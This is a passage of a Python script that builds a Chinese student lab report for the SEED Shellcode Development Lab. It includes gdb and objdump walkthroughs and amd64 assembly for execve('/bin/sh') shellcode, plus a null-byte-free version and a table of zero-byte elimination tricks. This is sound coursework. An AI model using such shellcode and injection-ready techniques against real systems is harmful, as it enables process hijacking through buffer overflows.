# -*- coding: utf-8 -*-
"""
build_doc.py —— 生成《Shellcode 开发实验》Word 实验报告
=======================================================

时间   : 2026-11-17
原因   : 交付物为 Word 文档，需把实验过程、原始输出与真实截图排版成册。
结果   : 输出 task/汇编语言/Shellcode开发实验_实验报告.docx（当前含 Task 1，其余章节留待补充）。

运行环境
--------
必须用 DSH 自带 Python 3.12（装有 python-docx 1.2.0）：
    C:\\Users\\LCY\\.dsh\\dsh-runtimes\\dsh-primary-runtime\\dependencies\\python\\python.exe

用法
----
    python script/build_doc.py
"""
from __future__ import annotations

import os
import sys

from docx import Document
from docx.enum.section import WD_SECTION
from docx.enum.table import WD_TABLE_ALIGNMENT
from docx.enum.text import WD_ALIGN_PARAGRAPH, WD_LINE_SPACING
from docx.oxml import OxmlElement
from docx.oxml.ns import qn
from docx.shared import Cm, Pt, RGBColor

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
SHOTS = os.path.join(_ROOT, "screenshots")
OUT_DIR = os.path.join(_ROOT, "task", "汇编语言")
OUT_NAME = "Shellcode开发实验_实验报告.docx"

BODY_FONT_CN = "宋体"
BODY_FONT_EN = "Times New Roman"
HEAD_FONT_CN = "黑体"
CODE_FONT = "Consolas"
INK = RGBColor(0x1F, 0x36, 0x45)


# --------------------------------------------------------------------------- #
# 低层排版工具
# --------------------------------------------------------------------------- #
def set_run_font(run, cn=BODY_FONT_CN, en=BODY_FONT_EN, size=10.5,
                 bold=False, color=None):
    run.font.name = en
    run.font.size = Pt(size)
    run.bold = bold
    if color is not None:
        run.font.color.rgb = color
    rpr = run._element.get_or_add_rPr()
    rfonts = rpr.find(qn("w:rFonts"))
    if rfonts is None:
        rfonts = OxmlElement("w:rFonts")
        rpr.append(rfonts)
    rfonts.set(qn("w:eastAsia"), cn)
    rfonts.set(qn("w:ascii"), en)
    rfonts.set(qn("w:hAnsi"), en)


def shade_paragraph(paragraph, fill="F4F5F7"):
    ppr = paragraph._p.get_or_add_pPr()
    shd = OxmlElement("w:shd")
    shd.set(qn("w:val"), "clear")
    shd.set(qn("w:color"), "auto")
    shd.set(qn("w:fill"), fill)
    ppr.append(shd)


def thick_bottom_border(paragraph, sz=8, color="1F3645"):
    ppr = paragraph._p.get_or_add_pPr()
    pbdr = OxmlElement("w:pBdr")
    bottom = OxmlElement("w:bottom")
    bottom.set(qn("w:val"), "single")
    bottom.set(qn("w:sz"), str(sz))
    bottom.set(qn("w:space"), "1")
    bottom.set(qn("w:color"), color)
    pbdr.append(bottom)
    ppr.append(pbdr)


def body(doc, text, indent=True, size=10.5, space_after=4):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(0)
    p.paragraph_format.space_after = Pt(space_after)
    p.paragraph_format.line_spacing_rule = WD_LINE_SPACING.MULTIPLE
    p.paragraph_format.line_spacing = 1.3
    if indent:
        p.paragraph_format.first_line_indent = Pt(size * 2)
    run = p.add_run(text)
    set_run_font(run, size=size)
    return p


def body_rich(doc, segments, indent=True, size=10.5, space_after=4):
    """段落内支持局部加粗：segments 为 [(文本, 是否加粗), ...]。"""
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(0)
    p.paragraph_format.space_after = Pt(space_after)
    p.paragraph_format.line_spacing_rule = WD_LINE_SPACING.MULTIPLE
    p.paragraph_format.line_spacing = 1.3
    if indent:
        p.paragraph_format.first_line_indent = Pt(size * 2)
    for text, bold in segments:
        run = p.add_run(text)
        set_run_font(run, size=size, bold=bold)
    return p


def heading(doc, text, level=1):
    sizes = {1: 15, 2: 12.5, 3: 11}
    before = {1: 14, 2: 10, 3: 8}
    p = doc.add_paragraph(style="Heading %d" % level)
    p.paragraph_format.space_before = Pt(before[level])
    p.paragraph_format.space_after = Pt(6)
    p.paragraph_format.keep_with_next = True
    run = p.add_run(text)
    set_run_font(run, cn=HEAD_FONT_CN, en="Arial", size=sizes[level],
                 bold=True, color=INK)
    if level == 1:
        thick_bottom_border(p, sz=6, color="C9D2DC")
    return p


def code_block(doc, text, size=8.5):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(4)
    p.paragraph_format.space_after = Pt(6)
    p.paragraph_format.line_spacing = 1.05
    p.paragraph_format.left_indent = Cm(0.4)
    p.paragraph_format.right_indent = Cm(0.2)
    p.paragraph_format.keep_together = True
    shade_paragraph(p)
    lines = text.split("\n")
    for i, line in enumerate(lines):
        run = p.add_run(line)
        set_run_font(run, cn=CODE_FONT, en=CODE_FONT, size=size)
        if i != len(lines) - 1:
            run.add_break()
    return p


def caption(doc, text):
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p.paragraph_format.space_before = Pt(2)
    p.paragraph_format.space_after = Pt(10)
    run = p.add_run(text)
    set_run_font(run, cn=HEAD_FONT_CN, en="Arial", size=9)
    return p


def figure(doc, filename, cap, width_cm=15.4):
    path = os.path.join(SHOTS, filename)
    if not os.path.isfile(path):
        raise FileNotFoundError(path)
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p.paragraph_format.space_before = Pt(6)
    p.paragraph_format.space_after = Pt(2)
    p.paragraph_format.keep_with_next = True
    p.add_run().add_picture(path, width=Cm(width_cm))
    caption(doc, cap)


def table(doc, headers, rows, widths=None, size=9.5):
    t = doc.add_table(rows=1, cols=len(headers))
    t.style = "Table Grid"
    t.alignment = WD_TABLE_ALIGNMENT.CENTER
    t.autofit = False
    tblpr = t._tbl.tblPr
    layout = OxmlElement("w:tblLayout")
    layout.set(qn("w:type"), "fixed")
    tblpr.append(layout)
    for i, h in enumerate(headers):
        cell = t.rows[0].cells[i]
        cell.text = ""
        par = cell.paragraphs[0]
        par.alignment = WD_ALIGN_PARAGRAPH.CENTER
        par.paragraph_format.space_before = Pt(2)
        par.paragraph_format.space_after = Pt(2)
        run = par.add_run(h)
        set_run_font(run, cn=HEAD_FONT_CN, en="Arial", size=size, bold=True)
        tcpr = cell._tc.get_or_add_tcPr()
        shd = OxmlElement("w:shd")
        shd.set(qn("w:val"), "clear")
        shd.set(qn("w:fill"), "E8EDF3")
        tcpr.append(shd)
    for row in rows:
        cells = t.add_row().cells
        for i, val in enumerate(row):
            cells[i].text = ""
            par = cells[i].paragraphs[0]
            par.paragraph_format.space_before = Pt(1)
            par.paragraph_format.space_after = Pt(1)
            par.alignment = (WD_ALIGN_PARAGRAPH.CENTER if i else WD_ALIGN_PARAGRAPH.LEFT)
            run = par.add_run(str(val))
            mono = val is not None and isinstance(val, str) and all(
                c in "0123456789abcdefABCDEF " for c in val) and len(val.strip()) > 8
            set_run_font(run, cn=CODE_FONT if mono else BODY_FONT_CN,
                         en=CODE_FONT if mono else BODY_FONT_EN, size=size)
    if widths:
        for i, w in enumerate(widths):
            t.columns[i].width = Cm(w)
            for row in t.rows:
                row.cells[i].width = Cm(w)
    doc.add_paragraph().paragraph_format.space_after = Pt(2)
    return t


def page_number_footer(section, prefix="第 ", suffix=" 页"):
    footer = section.footer
    p = footer.paragraphs[0]
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = p.add_run(prefix)
    set_run_font(run, size=9)
    run2 = p.add_run()
    set_run_font(run2, size=9)
    begin = OxmlElement("w:fldChar")
    begin.set(qn("w:fldCharType"), "begin")
    instr = OxmlElement("w:instrText")
    instr.set(qn("xml:space"), "preserve")
    instr.text = " PAGE "
    end = OxmlElement("w:fldChar")
    end.set(qn("w:fldCharType"), "end")
    run2._r.append(begin)
    run2._r.append(instr)
    run2._r.append(end)
    run3 = p.add_run(suffix)
    set_run_font(run3, size=9)


def header_text(section, text):
    p = section.header.paragraphs[0]
    p.alignment = WD_ALIGN_PARAGRAPH.RIGHT
    run = p.add_run(text)
    set_run_font(run, cn=BODY_FONT_CN, en=BODY_FONT_EN, size=8.5,
                 color=RGBColor(0x70, 0x78, 0x82))


# --------------------------------------------------------------------------- #
# 文档内容
# --------------------------------------------------------------------------- #
def build_cover(doc):
    for _ in range(3):
        doc.add_paragraph()
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = p.add_run("汇 编 语 言")
    set_run_font(run, cn=HEAD_FONT_CN, en="Arial", size=30, bold=True, color=INK)

    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p.paragraph_format.space_before = Pt(10)
    run = p.add_run("期 中 作 业 实 验 报 告")
    set_run_font(run, cn=HEAD_FONT_CN, en="Arial", size=20, bold=True, color=INK)

    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p.paragraph_format.space_before = Pt(26)
    run = p.add_run("SEED 2.0  Shellcode 开发实验")
    set_run_font(run, cn=HEAD_FONT_CN, en="Arial", size=16, bold=False,
                 color=RGBColor(0x2E, 0x5C, 0x8A))

    for _ in range(5):
        doc.add_paragraph()

    info = [("课　　程", "汇编语言"), ("实验项目", "SEED 2.0 Shellcode 开发实验"),
            ("姓　　名", "廖川缘"), ("学　　号", "20241120161"),
            ("提交日期", "2026 年 11 月")]
    t = doc.add_table(rows=0, cols=2)
    t.alignment = WD_TABLE_ALIGNMENT.CENTER
    for k, v in info:
        cells = t.add_row().cells
        cells[0].width = Cm(3.2)
        cells[1].width = Cm(6.4)
        p0 = cells[0].paragraphs[0]
        p0.alignment = WD_ALIGN_PARAGRAPH.RIGHT
        r0 = p0.add_run(k + "：")
        set_run_font(r0, cn=HEAD_FONT_CN, en="Arial", size=12)
        p1 = cells[1].paragraphs[0]
        r1 = p1.add_run(v)
        set_run_font(r1, size=12)
    doc.add_page_break()


def build_toc(doc):
    heading(doc, "目　录", level=1)
    items = [
        ("1  实验目的与环境", 0),
        ("1.1  实验目的", 1), ("1.2  实验环境", 1),
        ("2  背景知识", 0),
        ("2.1  什么是 Shellcode", 1), ("2.2  amd64 系统调用约定", 1),
        ("2.3  编写 Shellcode 的两个难点", 1),
        ("3  实验过程", 0),
        ("3.1  准备工作：获取实验包", 1),
        ("3.2  Task 1：编写汇编代码", 1),
        ("3.3  Task 2：编写 Shellcode（方法一）", 1),
        ("3.4  Task 3：编写 Shellcode（方法二）", 1),
        ("4  实验分析", 0),
        ("4.1  两种取址方法的本质区别", 1),
        ("4.2  消除 0 字节的手法汇总", 1),
        ("4.3  体积与数据对比", 1),
        ("4.4  几个值得注意的观察", 1),
        ("4.5  安全启示", 1),
        ("5  实验结论", 0),
        ("附录 A  hello.s 源码清单", 0),
        ("附录 B  mysh64.s（官方示例）", 0),
        ("附录 C  mysh64_z.s（去零版）", 0),
        ("附录 D  mysh_bash64.s（复杂命令）", 0),
        ("附录 E  myenv64.s（环境变量）", 0),
        ("附录 F  bash_sh64.s（方法二）", 0),
    ]
    for text, lvl in items:
        p = doc.add_paragraph()
        p.paragraph_format.space_before = Pt(2)
        p.paragraph_format.space_after = Pt(2)
        p.paragraph_format.left_indent = Cm(0.8 + 0.9 * lvl)
        run = p.add_run(text)
        set_run_font(run, cn=HEAD_FONT_CN if lvl == 0 else BODY_FONT_CN,
                     en="Arial", size=11 if lvl == 0 else 10.5,
                     bold=(lvl == 0))
    doc.add_page_break()


def build_ch1(doc):
    heading(doc, "1  实验目的与环境", level=1)
    heading(doc, "1.1  实验目的", level=2)
    body(doc, "本实验以 SEED 2.0 的 Shellcode 开发实验为对象，目的是把课堂上的汇编语言知识"
              "落实到一段真正能在进程里运行的机器码上，具体包括：")
    for item in [
        "掌握 amd64 汇编程序从源码到可执行文件的完整工具链：nasm 汇编、ld 链接、objdump 反汇编；",
        "能够从目标文件中准确取出「纯机器码」，并分清机器码与可执行文件其余内容（ELF 头、段表、符号表）的区别；",
        "理解 Shellcode 的两个核心约束——必须位置无关、必须不含 0 字节——并掌握对应的两种取址方法与去零技巧；",
        "通过实际调试与对比，理解执行 execve(\"/bin/sh\", argv, envp) 时三个参数寄存器（rdi、rsi、rdx）的作用。",
    ]:
        p = doc.add_paragraph(style="List Bullet")
        p.paragraph_format.space_before = Pt(0)
        p.paragraph_format.space_after = Pt(2)
        run = p.add_run(item)
        set_run_font(run, size=10.5)

    heading(doc, "1.2  实验环境", level=2)
    body(doc, "实验在官方提供的 SEED Ubuntu 20.04 虚拟机中完成，通过 SSH 远程操作，"
              "关键环境信息如下表所列。")
    table(doc, ["项目", "配置"], [
        ["虚拟机系统", "SEED Ubuntu 20.04（SEED 2.0 镜像）"],
        ["内核版本", "Linux 5.4.0-54-generic，x86_64"],
        ["主机名 / 用户", "VM / seed"],
        ["汇编器", "nasm 2.14.02"],
        ["链接器", "GNU ld 2.34"],
        ["反汇编 / 调试", "objdump（binutils 2.34）、gdb 9.2"],
        ["辅助工具", "xxd V1.10、objcopy、readelf、python3 3.8.5"],
        ["ASLR 状态", "randomize_va_space = 2（全开）"],
    ], widths=[4.2, 10.6])
    caption(doc, "表 1  实验环境")
    body(doc, "其中 ASLR（地址空间布局随机化）为全开状态（取值为 2），意味着程序每次运行时"
              "栈、堆、共享库的地址都会变化，因此 Shellcode 不可能写死绝对地址，"
              "只能在运行时自行求得所需字符串与数组的地址——这也是后续两个任务的技术出发点。")


def build_ch2(doc):
    heading(doc, "2  背景知识", level=1)
    heading(doc, "2.1  什么是 Shellcode", level=2)
    body_rich(doc, [
        ("Shellcode 是一段", False),
        ("位置无关（position-independent）的机器码", True),
        ("，通常以字节数组的形式（如 C 语言的 char 数组）被注入到目标进程的内存中执行。"
         "它不依赖任何链接器、也不依赖 libc，全部功能只能通过系统调用完成，因此体积很小，"
         "典型用途是调用 execve(\"/bin/sh\", …) 获得一个 shell——这也是其名称的来源。", False),
    ])
    body_rich(doc, [
        ("由于 Shellcode 往往借助缓冲区溢出等方式注入，注入手段常常把字节数组当作 C 字符串处理"
         "（例如 strcpy、sprintf），其中的 0x00 字节会被当作字符串结束符而截断数据，"
         "因此 Shellcode 还必须", False),
        ("不含 0 字节", True),
        ("。位置无关与无零字节，就是编写 Shellcode 的两条硬约束。", False),
    ])

    heading(doc, "2.2  amd64 系统调用约定", level=2)
    body(doc, "在本实验用到的 amd64（x86-64）平台上，Linux 系统调用按如下约定传递参数："
              "系统调用号放入 rax，前三个参数依次放入 rdi、rsi、rdx，随后执行 syscall 指令，"
              "返回值放在 rax 中。本实验只涉及两个系统调用：")
    table(doc, ["系统调用", "rax", "参数", "作用"], [
        ["write", "1", "rdi=fd, rsi=buf, rdx=len", "向文件描述符写数据"],
        ["execve", "59", "rdi=path, rsi=argv, rdx=envp", "执行一个程序"],
        ["exit", "60", "rdi=status", "结束进程"],
    ], widths=[2.6, 1.6, 6.4, 4.4])
    caption(doc, "表 2  本实验涉及的系统调用")

    heading(doc, "2.3  编写 Shellcode 的两个难点", level=2)
    body(doc, "第一是取址：Shellcode 中的字符串（如 \"/bin/sh\"）和指针数组（argv、envp）"
              "都在内存中，必须拿到它们的运行时地址。由于不能硬编码地址，标准做法有两条——"
              "把数据放在代码段并用 call/pop 从返回地址反推程序计数器，或把数据动态压入栈、"
              "直接用 rsp 取址。第二是去零：指令中的立即数 0、指向高地址的 64 位绝对地址等"
              "都会引入 0x00 字节，需要用异或清零、按字节赋值、移位、双字压栈等手法替换掉。")
    body(doc, "任务 1 只要求熟悉工具链并取出机器码，但已经能观察到这两条约束的影子："
              "hello 的 39 字节机器码中有 24 个 0 字节，且 mov rsi, msg 的立即数在目标文件里是 0、"
              "要靠链接器改写——这些正是后面任务要解决的对象。")


def build_ch3(doc):
    heading(doc, "3  实验过程", level=1)

    heading(doc, "3.1  准备工作：获取实验包", level=2)
    body(doc, "把官方 Labsetup.zip 上传至虚拟机家目录后解压，并建立任务目录。")
    code_block(doc, "mkdir -p ~/shellcode-lab && cd ~/shellcode-lab\n"
                    "unzip -o ~/Labsetup.zip\n"
                    "mkdir -p task1 && ls -l")
    figure(doc, "task1/01-labsetup.png", "图 1  解压官方实验包并建立 task1 目录")
    body(doc, "实验包内含 amd64 与 arm 两套示例：hello.s、mysh64.s、another_sh64.s、"
              "convert.py 及 Makefile。本实验在 amd64 平台进行，使用根目录下的 hello.s。")

    heading(doc, "3.2  Task 1：编写汇编代码", level=2)
    body(doc, "本任务要求走通「汇编源码 → 目标文件 → 可执行文件 → 运行 → 提取机器码」的全过程。")

    heading(doc, "3.2.1  源码分析", level=3)
    body(doc, "将 hello.s 复制到 task1 目录并查看内容：")
    code_block(doc, "cd ~/shellcode-lab/task1 && cp ../Labsetup/hello.s .\ncat -n hello.s")
    figure(doc, "task1/02-hello-source.png", "图 2  hello.s 源码")
    body(doc, "程序由 8 条指令组成：前 5 条构造 write(1, msg, 14) 并执行，后 3 条调用 exit(0)。"
              "字符串 msg 定义在 .rodata 段，末尾的 10 是换行符，故其长度为 13 + 1 = 14 字节。")

    heading(doc, "3.2.2  编译、链接与运行", level=3)
    body(doc, "依次执行汇编、链接并运行：")
    code_block(doc, "nasm -f elf64 hello.s -o hello.o\nld hello.o -o hello\n./hello; echo rc=$?")
    figure(doc, "task1/03-compile-link-run.png", "图 3  汇编、链接并运行 hello")
    body(doc, "其中 -f elf64 表示生成 64 位 ELF 目标文件（若为 32 位则应使用 elf32）。"
              "nasm 生成的是可重定位目标文件 hello.o（848 字节），ld 将其链接成静态可执行文件 "
              "hello（8888 字节）；由于只用系统调用、不依赖 libc，无需链接 C 库。"
              "运行输出 Hello, world!，进程返回码为 0。")

    heading(doc, "3.2.3  从目标文件提取机器码", level=3)
    body(doc, "真正意义上的 Shellcode 只有机器码，因此必须把机器码从目标文件或可执行文件中剥离出来。"
              "本实验用了三种手段，互相印证。")
    body(doc, "方法一为手册推荐的 objdump 反汇编，机器码就是反汇编清单中冒号后面的字节：")
    code_block(doc, "objdump -Mintel -d hello.o")
    figure(doc, "task1/04-objdump.png", "图 4  objdump 反汇编：冒号后的字节即机器码")
    body(doc, "方法二用 xxd 直接查看目标文件的十六进制内容。由 readelf -S 可知 .text 段在文件中"
              "起始于偏移 0x200、长度为 0x27（39 字节），对应 hexdump 的第 26～28 行；第 29 行起"
              "的 48 65 6c 6c … 即 .rodata 中的 \"Hello, world!\\n\"。")
    code_block(doc, "xxd -p -c 20 hello.o | head -30")
    figure(doc, "task1/05-xxd.png", "图 5  xxd 查看目标文件，.text 的 39 字节在 0x200 处")
    body(doc, "方法三更直接：用 objcopy 只导出 .text 段，得到不含 ELF 头的纯机器码，"
              "再用 xxd 打印，字节数正好是 39。")
    code_block(doc, "objcopy -O binary --only-section=.text hello.o hello.bin\n"
                    "wc -c < hello.bin\n"
                    "xxd -p hello.bin")
    figure(doc, "task1/06-shellcode-extract.png", "图 6  用 objcopy 抽出 .text 段：纯机器码 39 字节")
    body(doc, "三种方法得到的字节完全一致。按指令逐条对照如下：")
    table(doc, ["偏移", "指令", "机器码", "长度"], [
        ["0x00", "mov edi, 1", "bf 01 00 00 00", "5"],
        ["0x05", "mov rsi, msg", "48 be 00 00 00 00 00 00 00 00", "10"],
        ["0x0f", "mov edx, 14", "ba 0e 00 00 00", "5"],
        ["0x14", "mov eax, 1", "b8 01 00 00 00", "5"],
        ["0x19", "syscall", "0f 05", "2"],
        ["0x1b", "mov edi, 0", "bf 00 00 00 00", "5"],
        ["0x20", "mov eax, 60", "b8 3c 00 00 00", "5"],
        ["0x25", "syscall", "0f 05", "2"],
        ["合计", "8 条指令", "39 字节", "39"],
    ], widths=[1.8, 3.4, 7.8, 2.0])
    caption(doc, "表 3  hello 的机器码逐条对照")

    heading(doc, "3.2.4  链接前后的对比分析", level=3)
    body(doc, "把目标文件与链接后的可执行文件对照，可以发现一处关键差异：mov rsi, msg 的立即数。"
              "在 hello.o 中它是 8 个 0 字节，并伴随一条重定位记录；链接后才被填入 .rodata 的"
              "实际地址 0x402000。")
    code_block(doc, "readelf -r hello.o\nobjdump -Mintel -d hello | head -20")
    figure(doc, "task1/07-relocation.png", "图 7  重定位信息与链接后地址：mov rsi, 0x402000")
    body(doc, "原因在于汇编阶段 msg 的地址尚未确定，nasm 只能先填 0 并在 .text 偏移 7 处登记"
              "一条 R_X86_64_64 型重定位，由 ld 在链接时改写。由此可以得出一个重要结论："
              "hello 的这 39 字节并不是可以直接注入执行的 Shellcode，它依赖链接阶段确定的绝对地址，"
              "一旦换个进程或 ASLR 打开就无法使用；要想独立运行，必须像后续任务那样在运行时自行取址。")

    heading(doc, "3.2.5  本任务小结", level=3)
    body(doc, "本任务完成了工具链的贯通，并得到两点可量化的观察。其一，hello 的 39 字节机器码中"
              "共有 24 个 0x00 字节（约 61.5%），它们来自 mov 指令的立即数 0、mov rsi 的 8 字节"
              "零立即数以及小立即数的高位补零；若把它直接当 Shellcode 使用，会在字符串拷贝"
              "环节被截断，这就是任务 2 需要系统地消除 0 字节的直接原因。其二，mov rsi, msg 在"
              "目标文件中为 0、链接后才确定，说明代码对绝对地址有依赖，需要通过 call/pop 或 rsp "
              "在运行时自行取址。两点观察共同构成了后续两个任务的问题背景。")
    body(doc, "另外需要注意手册与实验包的一处不一致：手册 Listing 1 写的是 mov rdx, 15、"
              "注释为 write(1, msg, 15)，而 Labsetup.zip 中实际是 mov rdx, 14。经核对，"
              "\"Hello, world!\" 为 13 字节、换行符 1 字节，共 14 字节，因此 14 才是正确的长度；"
              "若按 15 输出，会把 .rodata 之后的一个填充 0 字节一并写出。本报告按实验包中的实际"
              "代码执行，结果见上图 3。")

    build_task2(doc)
    build_task3(doc)


MYSH64_S = """section .text
  global _start
_start:
    BITS 64
    jmp short two
one:
    pop rbx                     ; rbx = 返回地址 = &"/bin/sh"
    mov [rbx+8], rbx            ; argv[0] = &"/bin/sh"
    mov rax, 0x00               ; rax = 0
    mov [rbx+16], rax           ; argv[1] = 0
    mov rdi, rbx                ; rdi = &"/bin/sh"
    lea rsi, [rbx+8]            ; rsi = &argv[0]
    mov rdx, 0x00               ; rdx = 0
    mov rax, 59                 ; rax = 59 (execve)
    syscall
two:
    call one
    db '/bin/sh', 0x00          ; 命令字符串，零结尾
    db 'AAAAAAAA'               ; argv[0] 占位
    db 'BBBBBBBB'               ; argv[1] 占位"""


MYSH64_RAW = """section .text
  global _start
    _start:
  BITS 64
  jmp short two
    one:
  pop rbx

  mov [rbx+8],  rbx  ; store rbx to memory at address rbx + 8
  mov rax, 0x00      ; rax = 0
  mov [rbx+16], rax  ; store rax to memory at address rbx + 16

  mov rdi, rbx       ; rdi = rbx
  lea rsi, [rbx+8]   ; rsi = rbx + 8
  mov rdx, 0x00      ; rdx = 0
  mov rax, 59        ; rax = 59
  syscall
    two:
  call one
  db '/bin/sh', 0x00 ; The command string (terminated by a zero)
  db 'AAAAAAAA'      ; Place holder for argv[0]
  db 'BBBBBBBB'      ; Place holder for argv[1]"""


def build_task2(doc):
    heading(doc, "3.3  Task 2：编写 Shellcode（方法一）", level=2)
    body(doc, "方法一的核心思想是：把字符串和 argv[] 数组都放在代码段里，"
              "用 call 指令把「数据区的地址」压栈当作返回地址，再用 pop 把它取到寄存器中。"
              "这样既不需要硬编码地址，也不依赖任何外部符号。")
    heading(doc, "3.3.1  官方示例 mysh64.s 与取址原理", level=3)
    body(doc, "官方给出的示例代码如下：")
    code_block(doc, MYSH64_S)
    body(doc, "程序从 _start 开始先执行 jmp short two，跳到 call one 处。call 在跳转前会把"
              "「紧跟其后的那条指令的地址」压入栈，而紧跟 call 之后并不是指令，而是字符串 "
              "\"/bin/sh\" 的首字节，因此压栈的返回地址恰好就是这个字符串的地址。进入 one 后，"
              "第一条指令 pop rbx 把这个地址弹出到 rbx，至此就拿到了字符串的地址。"
              "整个过程不涉及任何绝对地址，天然与位置无关。")
    body(doc, "编译、链接并运行，可以看到程序成功启动了一个 shell（提示符变成 $）：")
    code_block(doc, "nasm -g -f elf64 -o mysh64.o mysh64.s\n"
                    "ld --omagic -o mysh64 mysh64.o\n"
                    "./mysh64\n"
                    "$ id\n"
                    "uid=1000(seed) gid=1000(seed) groups=1000(seed),4(adm),24(cdrom),27(sudo),"
                    "30(dip),46(plugdev),120(lpadmin),131(lxd),132(sambashare),136(docker)")
    figure(doc, "task2/2a-01-run-shell.png", "图 8  mysh64 运行后拿到 shell（id 输出为 seed 用户）")
    body(doc, "这里必须使用 ld --omagic 链接：程序要往代码段里写 argv[]，而默认的代码段是只读的，"
              "不加该选项会触发段错误。真实攻击中 shellcode 通常被注入到栈或堆等可写区域，因此"
              "不存在这个问题。")
    body(doc, "用 objdump 反汇编可以看到这段代码的机器码与 0 字节分布：")
    code_block(doc, "objdump -Mintel -d mysh64.o")
    figure(doc, "task2/2a-02-objdump.png", "图 9  mysh64.o 反汇编：多处立即数带 0x00 字节")

    heading(doc, "3.3.2  用 gdb 验证取址过程", level=3)
    body(doc, "在 one 处下断点并单步执行 pop rbx，观察 rbx 的取值：")
    code_block(doc, "gdb -q -nx ./mysh64\n"
                    "(gdb) break one\n"
                    "(gdb) run\n"
                    "(gdb) stepi\n"
                    "(gdb) print/x $rbx\n"
                    "(gdb) x/s $rbx")
    figure(doc, "task2/2a-03-gdb-address.png",
           "图 10  gdb 单步后 rbx = 0x4000a8，恰好指向 \"/bin/sh\"")
    body(doc, "结果表明：断点停在 0x400082（one 的第一条指令）时 rbx 还是 0；执行完 pop rbx 后 "
              "rip 变为 0x400083，rbx 变成 0x4000a8，而 x/s $rbx 打印出的正是 \"/bin/sh\"。"
              "这证实了 rbx 中的地址来自 call 压入的返回地址，而不是程序中写死的常量。")
    body(doc, "继续验证 argv 数组的构造。在两条 mov 都执行完之后（one+14）再观察 rbx+8 处的三个 qword：")
    code_block(doc, "(gdb) break *one+14\n"
                    "(gdb) continue\n"
                    "(gdb) x/3gx $rbx+8\n"
                    "0x4000b0:  0x00000000004000a8  0x0000000000000000\n"
                    "0x4000c0:  0x0010000000000001")
    figure(doc, "task2/2a-04-gdb-argv.png",
           "图 11  argv 数组：argv[0]=0x4000a8（字符串地址）、argv[1]=0")
    body(doc, "可以看到，代码段中原本的 \"AAAAAAAA\"、\"BBBBBBBB\" 两处占位已被改写："
              "rbx+8 处是 0x4000a8（即 argv[0] = 字符串地址），rbx+16 处是 0（即 argv[1] = 0，"
              "作为数组结束标记）。对应到源码，argv[0] 由 mov [rbx+8], rbx 这一行设置，"
              "argv[1] 由 mov rax, 0x00 与 mov [rbx+16], rax 这两行合作设置。")
    body(doc, "两条容易混淆的指令需要说清楚：")
    body(doc, "mov rdi, rbx —— 把寄存器 rbx 的值（字符串首地址）复制给 rdi，作为 execve 的第一个参数 "
              "filename；这是纯寄存器传送，不访问内存。")
    body(doc, "lea rsi, [rbx+8] —— 计算 rbx+8 这个地址本身并放进 rsi，作为第二个参数 argv。"
              "lea 只做地址运算、不读内存。若误写成 mov rsi, [rbx+8]，则会把 rbx+8 处存放的内容"
              "（指针值 0x4000a8）送入 rsi，语义完全不同，程序会因参数错误而失败。")

    heading(doc, "3.3.3  消除 0 字节（Task 2.b）", level=3)
    body(doc, "原始代码的机器码共 64 字节，其中有 12 个 0x00 字节。它们分布在四条指令上，"
              "逐条整理如下：")
    table(doc, ["偏移", "指令", "机器码", "0 字节数"], [
        ["0x00", "jmp short two", "eb 21", "0"],
        ["0x02", "pop rbx", "5b", "0"],
        ["0x03", "mov [rbx+8], rbx", "48 89 5b 08", "0"],
        ["0x07", "mov eax, 0", "b8 00 00 00 00", "4"],
        ["0x0c", "mov [rbx+16], rax", "48 89 43 10", "0"],
        ["0x10", "mov rdi, rbx", "48 89 df", "0"],
        ["0x13", "lea rsi, [rbx+8]", "48 8d 73 08", "0"],
        ["0x17", "mov edx, 0", "ba 00 00 00 00", "4"],
        ["0x1c", "mov eax, 59", "b8 3b 00 00 00", "3"],
        ["0x21", "syscall", "0f 05", "0"],
        ["0x23", "call one", "e8 da ff ff ff", "0"],
        ["0x28", "db '/bin/sh', 0", "2f 62 69 6e 2f 73 68 00", "1"],
        ["合计", "—", "64 字节", "12"],
    ], widths=[2.0, 4.4, 7.0, 2.2])
    caption(doc, "表 4  原始 mysh64 的 0 字节分布")
    body(doc, "针对这 12 个 0 字节，改写时用四种手法逐一消除：")
    table(doc, ["原指令（机器码）", "0 个数", "改写后（机器码）", "手法"], [
        ["mov rax, 0 (b8 00 00 00 00)", "4", "xor rax, rax (48 31 c0)", "异或自清零"],
        ["mov rdx, 0 (ba 00 00 00 00)", "4", "xor rdx, rdx (48 31 d2)", "异或自清零"],
        ["mov rax, 59 (b8 3b 00 00 00)", "3", "mov al, 59 (b0 3b)", "先清零，再只写低 8 位"],
        ["db '/bin/sh', 0 (末尾 00)", "1", "db '/bin/sh', 0xFF + 运行期 mov [rbx+7], al",
         "非零字节占位，运行时改 0"],
    ], widths=[5.6, 1.6, 6.2, 3.0])
    caption(doc, "表 5  0 字节的消除手法")
    body(doc, "改写后的完整代码如下（机器码 60 字节，0 个零字节）：")
    code_block(doc, """section .text
  global _start
_start:
    jmp short two
one:
    pop rbx
    mov [rbx+8], rbx
    xor rax, rax                ; 代替 mov rax, 0x00
    mov [rbx+16], rax
    mov [rbx+7], al             ; 把字符串结尾的 0xFF 改成 0x00
    mov rdi, rbx
    lea rsi, [rbx+8]
    xor rdx, rdx                ; 代替 mov rdx, 0x00
    mov al, 59                  ; 代替 mov rax, 59
    syscall
two:
    call one
    db '/bin/sh', 0xFF          ; 用 0xFF 占位
    db 'AAAAAAAA'
    db 'BBBBBBBB'""")
    body(doc, "运行结果与原始版本完全一致（仍能拿到 shell），并且机器码长度由 64 字节缩短为 60 字节：")
    figure(doc, "task2/2b-01-run-shell.png",
           "图 12  去零后的 mysh64_z 同样拿到 shell")
    figure(doc, "task2/2b-02-zerocheck.png",
           "图 13  去零前后对比：64 B / 12 个零字节 → 60 B / 0 个零字节")
    body(doc, "其中最后一条 db '/bin/sh', 0xFF 的修补值得说明：程序先用 0xFF 占位，"
